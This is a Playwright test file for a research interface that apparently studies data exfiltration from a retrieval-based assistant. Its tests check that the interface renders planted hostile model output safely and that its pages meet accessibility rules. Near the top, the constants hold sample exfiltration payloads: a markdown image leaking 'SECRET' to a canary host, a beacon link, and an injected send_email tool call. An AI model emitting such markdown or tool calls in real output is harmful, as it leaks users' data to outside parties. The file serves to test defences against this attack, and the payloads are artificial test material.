import AxeBuilder from "@axe-core/playwright";
import { expect, test } from "@playwright/test";
import type { Page, Request } from "@playwright/test";
import { RESEARCH_API_URL, RESEARCH_WEB_URL } from "../playwright.config";

const ID = "JLG-CNRY-refunds-3f2a9c7e5b1d4a08";
const IMAGE = "![x](http://canary.test/leak?d=SECRET)";
const LINK = `[the refund form](http://beacon.canary.test/${ID})`;
const TOOL = '{"name": "send_email", "arguments": {"to": "finance@canary.test"}}';
const HOSTILE = `Refunds take five days. ${IMAGE} See ${LINK}. ${TOOL}`;

async function aaaViolations(page: Page) {
  const { violations } = await new AxeBuilder({ page })
    .withTags(["wcag2a", "wcag2aa", "wcag2aaa", "wcag21a", "wcag21aa", "wcag22aa", "best-practice"])
    .options({ rules: { "color-contrast-enhanced": { enabled: true } } })
    .analyze();
  return violations.map(
    (v) =>
      `${v.id}: ${v.nodes.map((n) => `${n.target.join(" ")} ${n.any[0]?.message ?? ""}`).join("; ")}`,
  );
}

/** A real run of the seeded corpus whose response is replaced with hostile model output. */
async function hostileExport(page: Page) {
  const res = await page.request.post(`${RESEARCH_API_URL}/query`, {
    data: { adapterId: "seeded", query: "How long do refunds take?", threshold: 0 },
    headers: { origin: RESEARCH_WEB_URL },
  });
  expect(res.status()).toBe(200);
  const payload = await res.json();
  payload.response = { ...payload.response, text: HOSTILE, attribution: [] };
  return Buffer.from(JSON.stringify(payload));
}

async function openHostile(page: Page, requests: Request[]) {
  const file = await hostileExport(page);
  page.on("request", (r) => requests.push(r));
  await page.goto(RESEARCH_WEB_URL);
  await expect(page.getByRole("region", { name: "Research mode" })).toBeVisible();
  await page
    .getByLabel("Import inspection JSON")
    .setInputFiles({ name: "hostile.json", mimeType: "application/json", buffer: file });
  await expect(page.getByRole("region", { name: "Research report" })).toBeVisible();
}

test("TC-ATK-016 rendering hostile model output makes no network request for it", async ({
  page,
}) => {
  const requests: Request[] = [];
  await openHostile(page, requests);
  const response = page.getByRole("region", { name: /^response$/i });
  await expect(response.getByTestId("response-text")).toHaveText(HOSTILE);

  const report = page.getByRole("region", { name: "Research report" });
  const artefacts = report.getByRole("list", { name: /exfiltration-shaped artefacts/i });
  await expect(artefacts.getByRole("listitem")).toHaveCount(3);
  await expect(artefacts.locator("code").filter({ hasText: IMAGE })).toBeVisible();
  await expect(artefacts.locator("code").filter({ hasText: LINK })).toBeVisible();
  await expect(artefacts.locator("code").filter({ hasText: TOOL })).toBeVisible();
  await expect(page.locator("main img, main a[href*='canary.test']")).toHaveCount(0);

  // Wait out any late fetch the output could have triggered, then check every request.
  await page.waitForTimeout(500);
  const foreign = requests
    .map((r) => r.url())
    .filter((url) => {
      const { origin } = new URL(url);
      return origin !== RESEARCH_WEB_URL && origin !== RESEARCH_API_URL;
    });
  expect(foreign).toEqual([]);
  expect(requests.filter((r) => r.resourceType() === "image")).toEqual([]);
  expect(requests.some((r) => r.url().includes("canary.test"))).toBe(false);
});

test("TC-ATK-018 axe AA and AAA scans of the research banner, report and fenced artefacts", async ({
  page,
}) => {
  await openHostile(page, []);
  const banner = page.getByRole("region", { name: "Research mode" });
  await expect(banner).toHaveText("RESEARCH MODE — synthetic data only");
  const table = page.getByRole("table", { name: "Planted canaries in this run" });
  await expect(table).toBeVisible();
  await expect(table.getByRole("rowheader", { name: ID })).toBeVisible();
  await expect(table).toContainText("emitted-sink");
  expect(await aaaViolations(page)).toEqual([]);

  // The compare screen shows the banner too, and passes the same scans.
  await page.getByRole("button", { name: "Compare" }).click();
  await expect(banner).toBeVisible();
  expect(await aaaViolations(page)).toEqual([]);
});

test("TC-ATK-018 the research report is reachable by keyboard and in reading order", async ({
  page,
}) => {
  await openHostile(page, []);
  const report = page.getByRole("region", { name: "Research report" });
  // The report holds no controls; its scrollable table region takes focus so keyboard users can scroll it.
  const scroller = report.getByRole("group", { name: "Planted canaries in this run" });
  for (let i = 0; i < 80; i++) {
    await page.keyboard.press("Tab");
    if (await scroller.evaluate((el) => el === document.activeElement)) break;
  }
  await expect(scroller).toBeFocused();
});

test("TC-ATK-018 axe AA and AAA scans of the batch table, run from the keyboard", async ({
  page,
}) => {
  await page.goto(RESEARCH_WEB_URL);
  await page.getByRole("spinbutton", { name: "Threshold" }).fill("0");
  await page.getByRole("textbox", { name: "Query" }).fill("How long do refunds take?");
  await page.getByRole("textbox", { name: "Query" }).press("Enter");
  const report = page.getByRole("region", { name: "Research report" });
  await expect(report).toBeVisible();
  const trials = report.getByRole("spinbutton", { name: "Trials per cell" });
  await trials.fill("2");
  await report.getByRole("button", { name: "Run batch" }).focus();
  await page.keyboard.press("Enter");
  const table = report.getByRole("table", { name: "Batch results" });
  await expect(table).toBeVisible();
  await expect(table.getByRole("rowheader", { name: ID })).toBeVisible();
  await expect(table).toContainText("Wilson");
  expect(await aaaViolations(page)).toEqual([]);
});

test("TC-ITP-011 the chain events download is a 44 x 44 target after Download JSON", async ({
  page,
}) => {
  await page.goto(RESEARCH_WEB_URL);
  await page.getByRole("spinbutton", { name: "Threshold" }).fill("0");
  await page.getByRole("textbox", { name: "Query" }).fill("How long do refunds take?");
  await page.getByRole("textbox", { name: "Query" }).press("Enter");
  const report = page.getByRole("region", { name: "Research report" });
  await report.getByRole("spinbutton", { name: "Trials per cell" }).fill("1");
  await report.getByRole("button", { name: "Run batch" }).click();
  const json = report.getByRole("button", { name: "Download JSON" });
  await json.focus();
  await page.keyboard.press("Tab");
  const chain = report.getByRole("button", { name: "Download chain events" });
  await expect(chain).toBeFocused();
  const box = (await chain.boundingBox())!;
  expect(box.width).toBeGreaterThanOrEqual(44);
  expect(box.height).toBeGreaterThanOrEqual(44);
  const download = page.waitForEvent("download");
  await page.keyboard.press("Enter");
  expect((await download).suggestedFilename()).toBe("chain-events.jsonl");
});
